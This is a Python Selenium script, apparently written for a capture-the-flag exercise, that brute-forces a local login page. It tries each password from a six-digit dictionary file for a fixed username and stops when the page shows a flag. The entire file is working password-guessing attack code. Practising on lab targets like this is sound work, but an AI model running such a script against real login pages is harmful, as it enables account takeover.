from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
import time

# ====== 設定 ======
URL = "http://127.0.0.1:5000/login"
USERNAME = "vincent1234567890"
DICT_FILE = "6位數.txt"
SUCCESS_KEYWORD = "FLAG{"

# ====== 啟動瀏覽器 ======
driver = webdriver.Chrome()
driver.get(URL)
time.sleep(3)

# 讀取字典
with open(DICT_FILE, "r", encoding="utf-8") as f:
    passwords = [line.strip() for line in f]

for pwd in passwords:
    print(f"嘗試密碼：{pwd}")

    # 找輸入框
    user_input = driver.find_element(By.NAME, "username")
    pass_input = driver.find_element(By.NAME, "password")

    # 清空
    user_input.clear()
    pass_input.clear()

    # 輸入
    user_input.send_keys(USERNAME)
    pass_input.send_keys(pwd)
    pass_input.send_keys(Keys.RETURN)

    time.sleep(0.4)

    # 檢查是否成功
    if SUCCESS_KEYWORD in driver.page_source:
        print("🎉 成功！密碼是：", pwd)
        break

else:
    print("❌ 字典跑完，沒有成功")

print("程式結束，瀏覽器將保持開啟")
input("按 Enter 鍵後才關閉瀏覽器...")

driver.quit()

